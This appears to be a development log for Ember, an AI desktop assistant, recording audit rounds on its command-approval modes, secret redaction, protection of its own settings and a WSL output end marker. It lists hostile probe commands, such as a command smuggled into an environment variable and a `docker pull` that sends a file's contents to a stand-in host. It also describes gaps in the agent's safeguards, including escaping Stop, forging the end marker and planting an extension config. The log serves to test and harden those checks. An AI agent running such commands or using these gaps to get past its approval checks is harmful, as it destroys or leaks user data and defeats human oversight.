fed input Ember can't see asks, a URL list through `xargs curl` included. Against: friction. (24) **Ordinary KEY and
AUTH values are not hidden** (y10-6, restoring main): a name hides a value only when it says it is a secret (`SECRET_`,
`API_`, `PRIVATE_`, `SIGNING_`, `ACCESS_KEY`) or the value is key-shaped, so memory keeps `SORT_KEY=` and a router's
`AUTH` setting. Against: a secret under a plain `_KEY` name that isn't key-shaped reaches the model. (25) **Remote
extension servers run only through Ember's launcher**, a departure from handing the runtime a `type: "http"` address (§2
changes with it), so none follows a redirect with the plugin's key. Against: no launcher exists on macOS, so no
extension server, stdio or remote, runs there yet; an item added earlier there says “Didn't start” with why and offers
only Remove. (26) **The release notes are held under 125,000 in characters and in UTF-8 bytes**, the stricter unit,
since GitHub documents none. Against: about 1,845 bytes more trimmed than needed if it counts characters. (27) **Spoken
answers widened to refuse only**: `SPOKEN_YES` is unchanged, so what a person says to refuse, hold or hedge while a
question waits is told it wasn't an answer or taken as a no, and a short request with “leave it” in it is held as a
near-miss, not sent. (28) **Words that say Ember asks stay where a bump would re-ask everyone**: the first-use commands
card's “asks before every one” and “stops and asks you” (r10-modes-copy-y10-1, P2), the first-run consent's “always
before anything hard to undo” and its commands line (first-run-r10-7, -8, P3) are untrue in Autopilot or Assisted and
unchanged, because a change bumps `FEATURE_CONSENT_VERSION.commands` (which turns commands off for every existing user
and target until they agree again) or `CONSENT_VERSION`; the recommendation is a mode-neutral or per-mode commands card
with the commands bump and its note, and a test pinning Autopilot's body. (29) **The checks job gets 40 minutes, not a
split**: a split costs a second `npm ci` and build, and the limit alone covers the slowest run seen with about 10
minutes to spare.

**Consent and departures.** `CONSENT_VERSION` stays 10. `FEATURE_CONSENT_VERSION.extensions` went from 3 to 4 (the
extensions' cards now say Autopilot goes ahead and tells you, and the review card shows each tool's input words and
carries the heading round nine's c9-1 asked for), the round's one bump; nothing else on the tree touched a consent text
(first run's new microphone lines are status, and so are Home's new keyring notes). Recorded because they change what a
rule says: remote extension servers run through Ember's launcher and not in the runtime (§2 “Connectors”), the
provider's yes is sealed (§2 “Model service”), Assisted never clears a command the user's own words rule out or hold
back (§2 “Approvals”, §5), steps that may reach Ember's own files are refused in Autopilot (CLAUDE.md's “Never”), the
release body is counted in bytes as well as characters (docs/DEVELOPING.md §15), and “Use my own model provider” on
before its card is agreed leaves Copilot disconnected.

**Left.** Open for round eleven: CI's result for af2ec94 and the voice test that failed at 13292a3 (“CI after the
round”), the Windows fields with their own text providers (Chromium, WPF, Word) that may still hand their app the
foreground (round nine's entry), and what only CI's WSL jobs can show of the WSL end marker (below). By package, the
lists above. The re-rate's P3s that no package took up (those not named as fixed above):
accessibility-r10-1, -r10-2, accessibility-c10-1, -c10-2; companion-r10-2, -r10-3, -r10-5 (a “yes” typed into the Ask
box while a question is up gets no answer of any kind: P3 by the challenger), -r10-6 to -r10-8; first-run-r10-2 to
-r10-8 and -c10-1, -c10-2; home-r10-2 to -r10-4; install-docs-r10-4 to -r10-6 and -c10-1; integrations-r10-4 and -c10-1;
memory-r10-4 to -r10-7 and -c10-2, -c10-3; reliability-r10-2 and -c10-1; safety-privacy-r10-2 to -r10-5 and -c10-3;
tasks-approvals-r10-2 to -r10-5 and -c10-1; voice-listening-r10-2 to -r10-6 and -c10-1; voice-speaking-r10-3 to -r10-5
and -c10-1; commands-remote-r10-10 to -r10-12 and -c10-4; and round nine's lists wherever this entry doesn't name them
fixed (its integrations-c9-1 to -c9-5, integrations-x9-1's remote residue and the Stop at a run's end are, above). The
owner's, in addition to the Settled list: (15)'s rule for the daily question, (28)'s commands card, and whether Windows
needs the rule that takes the foreground back (above).

**The WSL end marker (merged after two reviews and a resolve; r9/wslio).** remote.yml's WSL1 job at b474faa (run
43532157051) got 4,128,768 of 4,194,304 bytes back through `wsl.exe --exec /bin/cat`, exactly 64 KiB short, with exit
code 0, after passing on every earlier run and since. Ember's job host doesn't relay stdout (it inherits it), so the
loss is taken to be in wsl.exe's relay as the Linux process exits (inferred: nothing public confirms it). The product
had the same exposure: a WSL command whose tail was lost was reported as complete, and one of Ember's fixed scripts
(facts, inspect, git facts, a script read, a sweep) cut short was read as whole. Now a WSL run's launcher runs the
command's text in a fresh shell of the same program and prints an end marker last, with a nonce the command can't know
(`EMBER_END`, read and unset); a fixed script carries a marker with a nonce per call, and `scriptDone` takes only
output that ends with it, so every caller fails closed (facts unreadable, unknown paths, no script read, a sweep that
"couldn't tell"). A run that ends without its marker is swept by its id: what still carries it is ended on Stop's own
ladder; if nothing does, the command did end and is reported with wsl.exe's exit code and its output marked cut; where
the distro stopped or the list couldn't be read, the model and the window are told the end didn't arrive and the
command may not have finished. The exit code is only ever the process's. The first review (wslio-x-1 to -x-9) found a
P1 in the first form (a subshell, in which `kill $$` ended the launcher and the rest ran on past Stop), a lost Ctrl+C
on dash and busybox, a forgeable fixed marker and a false "it ended"; the second (wslio-y-1 to -y-5) found `kill -9
$PPID` in pipes mode reopening the escape, which the sweep closes, and the over-corrected wording. Shown with real
shells (bash, dash, zsh, mksh, busybox sh; pipes and a PTY): 40 of 40 in wsl-launcher-shells.test.ts, Stop's cases the
same as at b474faa, and every launcher but WSL's byte-identical. The 4 MiB checks in wsl.test.ts run the tail across
the exit through the marker, and once through the runner. Left: only CI's WSL1 and WSL2 jobs run the launcher and
script texts on real wsl.exe; pipes mode never runs there (CI's distros have script(1)); "at least one of three whole"
would pass with two tails cut; zsh reads /etc/zshenv twice a command and `SHLVL` is one higher; the nonce can be read
from the launcher's environment by the command itself, which lets it forge only its own output's end.

### Product audit fixes, eleventh round (2026-11-14)

Each area was rated again at af2ec94 (a read-only checkout, built; round ten's pushed head when the re-rate began; round
ten's docs corrections, 2bf2fff, and the WSL end marker, 269c399, were pushed while it ran). All thirteen areas have a re-rater's score
and a challenger's. Scores (re-rater / challenger): Home 9.2 / 9.1; first run and setup 9.1 / 9.1; accessibility and
copy 9.1 / 8.6; tasks and approvals 8.7 / 8.6; reliability and platform 8.7 / 8.5; listening 8.6 / 8.5; speaking 8.6 /
8.5; models, providers, extensions and projects 8.6 / 8.4; companion and Ask 8.6 / 8.4; install, docs and developer
experience 8.6 / 8.4; memory 8.4 / 8.2; safety and privacy 8.4 / 7.8; commands, WSL and SSH 7.4 / 6.3. Home and first
run reached 9 from both (Home was 8.7 / 7.8 and first run 8.7 / 8.6 in round ten); accessibility, the only area at 9
from both then, fell to 8.6 from the challenger over accessibility-c11-1 (P2: Interactive's card and Home said Ember
asks before deleting or other dangerous commands, while one the user asked for exactly runs after a countdown). Safety
and privacy fell from 8.7 to 8.4 from the re-rater, and the challenger's 7.8 stayed. The round's P1s were in two
areas: commands' nine (the re-rater's commands-remote-r11-1 to -r11-4, r11-5 raised by the challenger, and the
challenger's c11-1 to c11-4: a shell given its script on stdin after `-`, curl's `--output FILE` read as
`--output-dir`, `duckdb -f`, secrets printed by container secret files and Redis, Python's own runners, Windows
certutil, `tar -C DIR -c`, Autopilot announcing a deletion or write of a target Ember can't resolve, and git's
tree-writing plumbing) and safety's one (safety-privacy-r11-1, a P2 by the re-rater, raised to P1 by the challenger because Ember's folder
typed in parts, or a Save As over settings.json, was only announced in Autopilot, and a planted extensions.json then
started as a server). The re-raters also listed P2s in companion (r11-1), install and docs (r11-1: 0.1.1's release
notes had 456 bytes left under the gate's limit), integrations (r11-1), memory (r11-1, r11-2), reliability (r11-1),
safety (r11-2, r11-3), tasks and approvals (r11-1), listening (r11-1, r11-2) and speaking (r11-1, r11-2), and the
challengers' P2s were accessibility-c11-1, companion-c11-1, integrations-c11-1, memory-c11-1, reliability-c11-1 and
tasks-approvals-c11-1. Commands were rated under the standard of the time, in which a dangerous or an unknown command
that ran unasked was a P1; the owner's rule below replaced it, and the next rating reads commands by it
(docs/APPROVALS.md).

**The owner's decision of 2026-11-14, and the error it corrected.** While round eleven's lanes were working the owner
answered, in their own words: “Unless they are dangerous commands, Ember shouldn't be asking for each and every
command that it wants to run. And we can split this work in Interactive, where only dangerous commands; and Assisted
is where if my request is about running those dangerous commands, then it should allow it; and Autopilot is where it
does everything autonomously without asking me questions, without asking me any permissions, anything.”
docs/APPROVALS.md (0575461) holds the rule verbatim, its table (an ordinary command, and a program, tool command or
option Ember doesn't know, run announced in every mode; something dangerous asks in Interactive, goes ahead in
Assisted when the person's own request was about it, and runs announced in Autopilot with no question), what
“dangerous” means and only means, what the modes never change, and how to apply it, and it says it wins over the code
and every other document. The integrator's error was one reading, applied three times: the standing instruction “never
weaken a safety rule; when in doubt, fail closed” taken as “when in doubt, ask”. (1) The closed default of the ninth
round made every program Ember had no row for ask; 73.1 % of what stopped running against 4d64d3a stopped for
`unknown.program` or `unknown.verb` alone (round nine's measurement), so that, in APPROVALS.md's words, about half of
the ordinary commands that used to run asked. (2) Autopilot, which the owner had asked to ask nothing, was given six
kept questions. (3) This round's commands brief said to “close by capability, with the safe side as the default”,
which meant asking about every option and every piece of code Ember did not know. Each was recorded as “settled by the
integrator, for the owner to overrule”, and the owner overruled all three. The lesson APPROVALS.md states, which the
round's later briefs and CLAUDE.md now carry and the next re-rate's rubric is to: recognise danger better (a dangerous
command that runs unasked in Interactive is still the worst kind of bug here, and is fixed by recognising what the
command does, however spelled), refuse or keep output from the model where something must be protected without a
question, and count a question about an ordinary command, or any question in Autopilot beyond the person's and the
organisation's own settings, as a defect. The integrator stopped the two lanes that had the opposite steer (r11cmd and
r11ui), kept their earlier commits where they still held under the table (seven of r11cmd's, 8ba3a3f to c326202, and
five of r11ui's, c1dfc6b, 6330ae8, d2ea950, f94b843 and 525947e, of which 6330ae8 was later reverted on review), and
relaunched them with briefs that cite APPROVALS.md. r11safe and r11integ, whose work the decision didn't touch,
carried on. §2's “Approvals” and “Commands” rows now say the rule as built, marked “Changed 2026-11-14”.

**What the decision overrules.** Nothing above is rewritten; these items of the ninth and tenth rounds' “Settled by
the integrator” lists, and the 12 November section's, no longer hold as written, each where it says so. The 12
November section's (3), Autopilot's three kept questions (secrets, outliving the kill switch, and the organisation's
and the user's switches): only the last stays, the other two become “runs, its output withheld from the model” and
“runs, announced as one Stop will not reach”. Its (7), Assisted's check never clearing a command that would read or
print secrets or outlive the kill switch: the check may clear both now, the secret's output withheld and the other
announced as outliving Stop. The ninth round's first list: (1), a program Ember doesn't know asks in Autopilot, and
(2), Assisted never clearing one the words don't name: both withdrawn, such a program runs announced by name in every
mode; (4), Autopilot's sixth question, a command of the same kind of danger as one the user said no to: it is refused
instead; (3), after a no everything that may be the refused thing asks, never announced by Autopilot: stands in
Interactive and Assisted, and in Autopilot a command like a refused one is refused as an app step already was; (5) to
(8) stand. Of that list's judgement calls, a word Ember can't resolve handed to a download-and-run asking in Autopilot
no longer asks: it still counts as handing the code a secret (`secret.handed-to-download`), so in Autopilot it is
announced with its output withheld from the model (`npx tool $(date +%F)`, probed at 26f8d5f; it is not read as a
target Ember can't name), and every `service.*` command and registry write asking in Autopilot is now announced, as
one Stop will not reach. The third checkpoint's (9), the env launchers asking as
programs Ember doesn't know: withdrawn, a launcher's command is judged as the command it runs (`cross-env
NODE_ENV=test jest` runs, `cross-env FOO=1 printenv` asks as a secret reader); (10), terminal tab and session listings
asking as unknown verbs: zellij's and it2api's listings are now filed as `secret.terminal` and, as remote-control verbs
Ember doesn't know, `unclear.terminal-verb`: they ask in Interactive, are never shown to Assisted's check and, like
every remote-control verb Ember doesn't know, are refused in Autopilot (`zellij action query-tab-names` and `it2api
list-sessions`, probed at 26f8d5f); (11), “ask me
first” making Autopilot ask: Autopilot refuses it as words that rule the command out. (12) to (14) stand. The tenth
round's (19), Assisted holding ruled-out words in code, “as it asks in Autopilot”: Autopilot refuses; (21),
`unclear.remote-command` among the questions Assisted never checks and Autopilot keeps: as code Ember can't read, it
goes to Assisted's check and Autopilot announces it; (22), task-written code asking by name: it still asks in
Interactive, goes to Assisted's check and is announced in Autopilot, and (23), the three wider questions: they ask in Interactive and, in Autopilot, each is
announced, a secret search with its output withheld. (15) is built, as the integrator recommended it (below), and
(28), the commands card, is answered by the decision and built: one text for every mode, bumped. (16) to (18), (20)
and (24) to (27) and (29) stand.

**r11-commands** (lane r11cmd; 23 commits over 269c399, to 11dfeac). The earlier, stopped run's recognition of the
re-rate's findings stays (commands-remote-r11-1 to -r11-5, c11-1, c11-2, 8ba3a3f to c326202). Then, with each test
seen failing first: commands-remote-c11-3 (e8c09be: a deletion or a write whose target Ember can't name, `$X`, `$(…)`,
`~bob/x`, carries `unclear.unresolved-target`, is never shown to Assisted's check, asks in Interactive and, because it
may be Ember's own records, is refused in Autopilot with “name the place plainly”); fc30779 (a program, verb or option
that is merely unlisted is `unknown.*`, and sqlite3's `-A` is `sqlite.archive`, a destroy); a247d08 (the owner's rule:
decide.ts rule 9b announces a command whose only findings are `unknown.*` as “Running X, which I don't know.”;
Autopilot's `autopilotAsks` keeps only “organisation” and “user”, and its refusals are the user's words, an unresolved
target and a terminal verb; a secret's command is announced with its output withheld, `WITHHELD_OUTPUT` in place of
the shaped text, `outputWithheld` in the audit; a command that outlives Stop says so, `outlivesStop`; Assisted's check
takes secrets and outliving Stop; gate 2 on a remote follows; the Assisted and Autopilot cards reworded, assisted 2 to
3 and autopilot 2 to 3, 4 after the merge's repair (e2f1866); Home's commands intro), together with the recognition that replaces the closed default,
`unknownDoes` in classify.ts (the words of an unknown program's name, verb and operands: delete, publish, secret and
system words, an address, `NAME=value` read as a file, a home folder; installers, daemons, mounts, wine, notebooks; a
launcher's command; the terminals' remote-control verbs; 41 of the danger-family commands in the generated data had
been announced, 17 are now, all inert); c11-4 (60e343d: `git read-tree --reset` and `-u`, `checkout-index -f`,
`submodule deinit` and `update -f` are `git.discard`); y10-7 (e803207: `kubectl` and `oc get` of a workload or
ConfigMap with `-o yaml`, `json` or `template`, `helm get values -a` and `helm get all` and `manifest` are
`secret.cloud`). Review x (x11-1, x11-2 P2, x11-3 P3), repaired in 9e2e428, 1c661c8, aedcb75 and a90c771: a remote's
own sent-back `unclear.unresolved-target` or terminal verb was announced in Autopilot, an unknown program ran over the
user's words against it (it asks, or in Autopilot is refused), and the worker was told an unknown program asks. Review
y (y11-1 to -y11-4 P1, -y11-5 to -y11-8 P2), resolved plainly, never by reverting the owner's rule: a secret kept from
the model reached it through a file the command wrote (f983a85: in Autopilot a secret command that writes a file Ember
can name is refused, Assisted's check never clears it, and every later output in the task is withheld), an unknown
wrapper hid `mkfs`, `printenv`, `env` or `fc` (0359ed8: each of its first three operands is tried as a command on its
own), an unknown runner ran a file the task wrote (654681b), Autopilot announced a write or deletion of a place it
couldn't name (d9f1b82: behind `xargs` or `parallel`, with an unresolved word, or `dd`, `sed`, `perl`, `rsync`, `tee`,
`sponge` given one; 8 of 9 probes, `tar -xf x.tar -C "$D"` finds nothing in any tree), certutil's key verbs (b546071),
workload environment printouts (2788c88, in part) and more ways of saying not to use a program (11dfeac, in part).
Measured at 11dfeac: `npm test` 535 files, 17,705 passed, 20 skipped; the commands comparison was still probing when
the stage had to report, and was re-run at the merge. **Left:** y10-9 (P2: a no the matcher misses: “Don't, under any
circumstances, push.”, “leave the remote alone”, “leave the database alone”, “don't run anything as root”); y10-4 (P2:
`docker pull x.example/$(cat notes.txt)`); y11-6's rest (P2, the owner's: `kubectl describe pod` prints literal
environment values and still runs, because it is on the everyday list); y11-7's rest (P3: “X is broken, so skip it”
doesn't rule X out, and rule 9b reads `ruledOut` where the flow reads `wordsRuleOut`); y11-8 (P2, as on main, a design
call: aria2c, axel, `gh release download`, `aws s3 cp`, `rclone copyto`, `pandoc -o`, `convert`, `perl -i` and
`sponge` write over a file unasked); y11-4's rest (P3: `tar -xf x.tar -C "$D"` runs everywhere, and `sed "$F"` used
only to read is refused in Autopilot, stricter than needed); y11-1's rest (P3: a secret written where Ember can't see
it is withheld only for the rest of that task); y11-2's rest (P3: `etcdctl del --prefix /` is refused, read as the
`del` of del-cli); `SECRET_KEY_BASE` in a `name:` and `value:` pair isn't redacted from Interactive's output; `pwsh
run.ps1` from bash is announced; `sed -i "$F"` runs in Autopilot; what the danger probe found running as on main,
`icacls . /grant Everyone:F`, `takeown /f .`, `git pull origin main --force`, `git remote remove origin`, `FOO='exec
rm -rf ~' make`, `export GOFLAGS=-toolexec=/tmp/x` and `Start-BitsTransfer …`; and the files `jpegoptim`, `optipng`,
`dos2unix`, `pngquant --force` and `sponge` rewrite in place yet run as ordinary, which makes the cards' “asks before
a command it knows is dangerous” true only of what the classifier knows (the classifier's gap to close, not a reason
to ask).

**r11-safety** (lane r11safe; fix 4f462a0 to 4fc352f, repair, resolve). safety-privacy-r11-1 (P1, 4f462a0): what a
field or a file dialog holds, not only the step's own text, is judged. The text a field holds once the step is taken
(typed, already held, appended, inserted at each caret place) goes through the same refusal as a typed path; a
dialog's fields, path bar, chosen rows and controls naming the folder are refused; a dialog whose words name one of
Ember's files, a file dialog whose name and folder can't be read whole, and a Save, Open or Enter in one ask every
time and are refused in Autopilot, so a path typed in pieces, a glob, a drop-down's value, an 8.3 name and “A file
named settings.json already exists” are caught where the step is judged. -r11-2 (bbb22e7): in a file manager, a step
that deletes, cuts, renames or trashes chosen rows while they hold Ember's data or policy folder, or can't all be read
in the home folder, asks and Autopilot refuses it. -r11-3 (4c87c3b): the question for such a step says so (“This may
be my own settings or my record of what I did, so say no unless you asked for that.”). integrations-c11-1 (0a602a2):
after a no in the conversation, an extension's changing tool asks in Interactive and Assisted and is refused in
Autopilot (the Confirmer's deny reaches the extensions service, which the merge then scoped to the task that heard it,
below). integrations-r11-1 (2107ad3): a yes to the own provider's card the audit log couldn't record is undone and
says so. reliability-r11-1 (5ad3260): without a keyring the provider's yes lasts until Ember closes, and Home says so
under Model provider and when a start put it back. reliability-c11-1 (1d90a6b): a failed audit append is cut back, so
the first entry after a full disk isn't lost to a torn line. Review x (x11-1 P1, x11-2 to -x11-4 P2, x11-5 P3),
repaired in 97f36ee, b3e6041, 2aedc5d and 5a9116b: both readers cut a field's text at 200 characters, so a path whose
Ember part lay past the cut read as ordinary (the sidecar and the Windows and macOS host now mark `textCut`; checked
with a real GTK chooser under Xvfb, 262 characters ending in `../.config/ember/extensions.json`: read as cut, asks,
Autopilot refuses); “read whole” is no longer decided from the words alone (97f36ee's first form made every GTK Save
ask and be refused, found by the real read and corrected in b3e6041); a file dialog is known by its shape in any
language, an editable combo box too; Home is known by the folders it shows as well as by its title. Review y (y11-1 to
-y11-4 P2, y11-5 P3), resolved: a real GTK Save three folders inside Ember's models folder, whose scrolled path bar
had lost the folders above, was read as whole (1f22845); the text a document already holds is no longer judged as a
typed path, so a README that mentions `~/.config/ember/settings.json`, and “It takes ~5 minutes” on Windows, are typed
into as before (97a33fd); a translated Move to Trash, Cut or Rename on the folder above Ember's, in any language, asks
and Autopilot refuses it (a07746f); Windows' trailing dot and `::$DATA` can't hide settings.json (0e6e5a5). **Left:**
extensions.json is still trusted without a seal, so a planted one that is read at a start still counts; a no on a
prompt-window card (a remote's gate 2, a consent card) doesn't reach the extensions gate; Explorer's context menu is a
window of its own whose rows Ember doesn't read, so only a window titled like Home or the user's folder asks; real
Windows Save As and macOS save sheets, and macOS's “Where:” pop-up, haven't been read (if they mark something omitted
without showing a path, every Save in Notepad or TextEdit asks in Interactive and is refused in Autopilot: fail
closed, to check in CI's Windows and macOS jobs before release); a real chooser whose folder shows only in a part
Ember doesn't read, with an ordinary name in its field, passes as read whole; Nautilus hides `.config`, so a Home read
with hidden files not shown relies on the choice being read whole; the logger joins a torn line as the audit log did
(P3, logs only); and x11-5 (P3: 5ad3260 alone fails the Home journey that 4fc352f repairs, and three repair commits'
bodies run 91 to 93 columns, neither rewritten because the lane may not rewrite).

**r11-memory** (lane r11safe, after r11-safety; fix 933947b to a8174d2, repair, resolve to 7bbce5f). memory-r11-1 and
-c11-1 (P2, 933947b): the guard read credentials by sentence shapes, so each word order was a new gap; it now reads a
credential's value (`credentialValue`: a key or token by its shape, a password's shape beside a thing people sign in
to, a lone word where a credential's or a sign-in thing's name stands in any position, a user and any value after a
sign-in thing, NHS-style health numbers); 11 of the re-rater's 13 and 9 of the challenger's 14 probe phrasings were
kept before and none is now, at no cost on the 1,998 sentences memory's own tests keep (0 newly refused apart from the
intended cases). -r11-2 (P2, 10551c6 and c46f33e): a password or PIN named as a topic of work, not as a value
(“Handles password resets”), is kept (the IT and helpdesk roles refused 7 of 10 before, 0 now), and Tell me about you
says which answer wasn't kept and why and lets first run go on. r10-memory-y10-2 (a8174d2): the integrator's
recommended rule for the daily question is built (Settled (15) below): text in Home only, never spoken, never the
bubble, and only about a name the user called their own person or project in a request. Review x (x11-1 P1; x11-2 to
-x11-4 P2), repaired in 0955ffd, 151587f, f8593b4, f172f52 and f125e1d: a value bound to a password topic by anything
other than a clause of its own (“password reset sunshine”, “PIN pad 4821”) was kept, a password ending in “-ly” or
“-ed” after a credential's name, an API key or web token with few digits, and first run's wording when memory can't be
read. Review y (y11-1 P1, -y11-2 P2, -y11-3 and -y11-4 P3), corrected: a phrase that says where or for whom a password
topic is now names one thing (the review's 27 sentences are all refused now, and the 21 role sentences are still kept)
(83c0801), a key by a known prefix with 12 or more letters and digits after it, or 24 or more characters alone, is
refused (4e2a038), the reply to the daily question no longer says the name (“Thanks. I'll remember that.”) and the
field's `aria-describedby` goes with its `aria-invalid` (d6c00cc, 7bbce5f). **Left:** y11-1's rest (P3: a value that
could be a company's name after “for” or “and” in a password topic is kept: “Password reset for marmalade”, “IT
support: password resets and marmalade”); y11-2's rest (P3: a mixed-case key of 16 to 23 characters with few digits,
alone, with no known prefix or key's name, is kept); the dictionary-word class (“My Netflix is sunshine”, “Logs in
with Sunshine”, “Remember Pinecone7 for the Wi-Fi”, “Discord: hunter2”, “Password manager is tangerine”, “The cabin
Wi-Fi is dragonfly”, “Netflix dragonfly”, “Use dragonfly for Netflix”, “Netflix: correct horse battery staple”, “NHS
9434765919”, “Heroku key 9b2f4e1a”), which needs a dictionary; first run stays on Tell me about you while memory is
unreadable (x11-4, P3); and memory-r11-3, r10-4, r10-5, r10-6, c10-3 and c11-2 (P3s no package took).

**r11-copy** (lane r11ui, over the owner's table). The class: a sentence that says Ember asks first, or what a mode
does, untrue under the new rule. tasks-approvals-r11-1 and -c11-1 (rootFactOnly, c1dfc6b): the root or administrator
fact is a reason only where a card asks, so Autopilot's remaining questions give their real reason and an announcement
says the root fact alone. install-docs-r10-4 (d2ea950): the setup check says it borrows the mouse only with the user's
OK, in every mode. accessibility-c11-1 (f94b843, then 4759565): Interactive's card names what is dangerous. Settled
(28) (f28e9ec, first run 525947e): the commands card is one text for every mode (`app/shared/commands-card.ts`:
ordinary commands and ones Ember doesn't know run, “dangerous” defined, the exception for a command asked for exactly,
Assisted's check, Autopilot asks nothing of its own, the user's no is never run again, the organisation's and the
user's own switch ask, a secrets command's output kept from the model in Autopilot, as root every command asks, in
Autopilot after a countdown), with `FEATURE_CONSENT_VERSION.commands` 1 to 2, and first run's consent
(`CONSENT_VERSION` 11, with its `CONSENT_CHANGES` line) says what asks and that a command Ember doesn't know runs and
Ember says so. The three mode cards say what each mode does (4759565): Interactive's names the dangerous classes and
says code Ember can't read asks (autonomy 5), Assisted's says the check may clear secrets and what outlives Stop and
never a step the user said no to or ruled out (assisted 3), Autopilot's lists no question it dropped and says what it
does instead (autopilot 3; 4 after the merge's repair, below). Home's Commands intro, each mode's line, Apps & privacy's fold,
README's “How Ember asks” and COMMANDS-WSL-SSH.md §2.5b follow; one phrase for the exception, `EXACT_ONLY` (“only
deletes or overwrites data, publishes something or changes the system”), stands on every card and line, pinned by a
test that compares it with the classes `matchIntent` can announce. Review x (x11-1 to -x11-4 P2, -x11-5 to -x11-7 P3)
and y (y11-1 and -y11-3 P1, -y11-2 P2, -y11-4 to -y11-6 P3): the exception wording (4bf571f), a privileged line that
said what the code does (1cf852a), Before Ember starts' hand line (4bf571f), the Autopilot-with-root regression test
that pins the two asks Autopilot keeps (99bc6ea), §2.5b (9de63ee), onboarding's “Each asks you before it turns on.”
(c2e5293), Autopilot's card on a command that deletes, changes or reads something it can't name (1d80675), the promise
to hold to the user's words narrowed to commands, since only commands hold to them (e6a5cb5), and the macOS setup
check's mouse and keyboard line naming Ember once (93a396a). Reverted: companion-r11-1's and -c11-1's fix (6330ae8, by
5c5c8e9), because a background task's announcement became the bubble's holder for up to 30 s and held the foreground
task's own “without asking” line and a guide's step off (y11-3, P1); the two tests the revert added pin that the
foreground's borrow announcement reaches the screen beside a background one and a guide step shows at once, and both
findings are open again. **Left:** companion-r11-1 and -c11-1 (P2: a background task's announcement and its “A command
is waiting for you to type in the command window.” reach only its corner card, as on main; a fix has to queue behind
the foreground's and a guide's lines instead of holding the bubble); y11-5 (P3: the commands card says only Autopilot
withholds a secrets command's output, yet Assisted's check clearing one withholds it too, which would need `commands`
3); and, from the merge, that Assisted's card is 226 words under a limit the merge raised from 220 to 230 (integ-x-7,
P3: shorten it under its next bump instead).

**r11-voice** (lane r11ui, after r11-copy; fix a887b70 to c7dcc46, repair 26cdf24 and 293811f, resolve 4c8b430,
bfcf4b0 and eca9815). voice-listening-r11-2 (P2, a887b70): said by name while a question waits, a correction or
instruction (“don't email Bob, email Sam”, “it's not loading”) is a request again, as at a wake or with conversations
off; nameless “No, I meant the other file.” is still a near-miss. -r11-1 (P2): an utterance made only of answer words
with one that says so, up to six words and not asked as a question (“Yes, absolutely.”, “Exactly, do it.”,
“Affirmative.”: 20 unlisted yeses) is a near-miss in every window, told once that it wasn't an answer and never sent;
no yes was added (`SPOKEN_YES` and `spokenAnswer` are untouched, and 7 leads times 5 tails of every refusal, hold and
near-miss never allow), since accepting them as yeses is the owner's. voice-speaking-r11-1 and -r11-2 (a29ac77): a
passage read out is told by its own body: short words a language shares with English count for both sides in
`languageOf` only, a sixth of its words suffices in a passage, and any one-line “Label: value” whose words are in no
other language is Ember's header; emails Kitten had read wholly with English sounds after a plain lead-in were 12 of
40 and 5 of 25, and are 0 of 40 and 0 of 25 now, with 0 closings wrong. The test of the answer window (c7dcc46: “never
takes a refusal said as Ember stops reading…”) checks each rendition against what the recogniser wrote, as 9a98a19 did
for the first (the cause of the failure at 13292a3 was chance, below). Review x (x11-1 and -x11-2 P2, -x11-3 to -x11-5
P3), repaired in 26cdf24 and 293811f: a yes put with a word or two more by name, an assent not on any list (judged by
what it can't be: no verb Ember acts on, no question, no report; “Mm-hmm.” and “Uh-huh.” give the note), “Do you
agree” without its mark, and a Polish, Czech, Norwegian, Turkish, Hungarian or Romanian email that a
sixth-of-its-words rule had sent to a Portuguese, French or Spanish voice (now Kitten's). Review y (y11-1 P1, y11-2
and -y11-3 P2, y11-4 P3), corrected: a change of approval mode said while a question waits is never held (“Hey Ember,
autopilot off.”), by name what isn't an answer is a request again, South Slavic, Baltic and Catalan emails stay
Kitten's (4c8b430, bfcf4b0; eca9815 puts the pure intent file into remote.yml's path list). Measured: at bfcf4b0 `npm
test` 17,664 passed and 1 failed (remote-workflow.test.ts: spoken-answer.ts now imports a file that remote.yml's path
lists didn't name), fixed in eca9815, where its 9 tests pass; the voice suite 43 passed and 1 skipped on WebAssembly
and 44 on the C API. **Left:** voice-listening-r11-3 (P3: the unclear note is said once per question) and -c11-1
(“Yeah, no.” isn't a deny); by name, a yes that leads a request (“Ember, yes, send it.”) goes to Copilot as a request
while the question stays up, and an assent not on the list (“Hey Ember, agreed.”) is a request, as on main; nameless
short requests made only of a noun (“Dark mode.”, “Gedit.”, “Volume up.”) are held with the note while a question
waits (never sent, never a yes); a Galician email is read by a Portuguese voice, and other unlisted languages with no
letter of their own may still be told as a listed one at a sixth of their words (P3); an email with no lead-in at all
is still Kitten's in 3 of 40 and its closing is said in the passage's voice; a bare “José:” closing; short passages
under 60 letters; and the unlisted yeses (“their like”), which the owner may want accepted.

**r11-notes** (lane r11integ; 34a6fb1, 4431f4b, 0ab8e3b). install-docs-r11-1 (P2): 0.1.1's release notes had 124,515
bytes (122,403 characters) at 269c399 (456 bytes left at af2ec94, where it was rated), 485 under the gate's refusal and 71 % audit history. The 0.1.1 section was rewritten for
users and administrators in the file's own voice: 68,749 bytes and 67,780 characters at 34a6fb1, 68,884 and 67,903 at
0ab8e3b, so more than 56,000 bytes under GitHub's limit. 279 bullets of the old section were ticked twice against a
checklist (a token diff of every quoted string, code span and number), and what was restored by the second pass is
kept; examples and spellings were dropped on purpose and docs/COMMANDS-WSL-SSH.md, which the notes link, lists them.
`test/unit/release.test.ts` now keeps 25,000 bytes free and refuses review ids and dated audit headings, with a guard
that knows the audit's ids from product words (all 159 distinct parenthesised ids in PLAN.md and the tests match, none
of the product words does); docs/DEVELOPING.md §15 says how to write a version's section. The WSL end marker line is
in (“A WSL command's output is never taken as whole without its end.”). Review x (r11-notes-x11-1 P2, -x11-2 and
-x11-3 P3): the notes said cards were “asked again” that 0.1.0 never had (memory's, the provider's, the extensions');
now only Interactive is offered once after the update and what is new since 0.1.0 shows its card the first time it is
turned on; “Ember ends whatever it finds the run left running”, not always; the guard's area list. Review y (y11-1 P2,
y11-2 P3): the warning that a one-word yes said as a question can still be taken as a yes is back in Known issues and
limits, and routines are named among what is new. After the owner's decision the mode and commands bullets were
brought to the table (b7f91c5) and the root line corrected (9aa951b, integ-x-8). Nothing left open by this package.

**The WSL end marker.** It was merged at 269c399 (the lane's own merge of af2ec94 at 23c7765 first), after the first
review (x-1 to x-9), the repair and the second (y-1 to y-5) and the resolve described at the end of round ten's entry;
that entry's “Not merged yet” paragraph is out of date, and its closing paragraph is the record. CI at 269c399 was
green, and remote.yml's WSL 1 and WSL 2 jobs ran the new launcher. **Left** from the lane's notes, P3 for the next
round: wslio-x-10 (in pipes mode the marker comes only on stdout, so a lost stderr tail isn't noticed); wslio-x-11
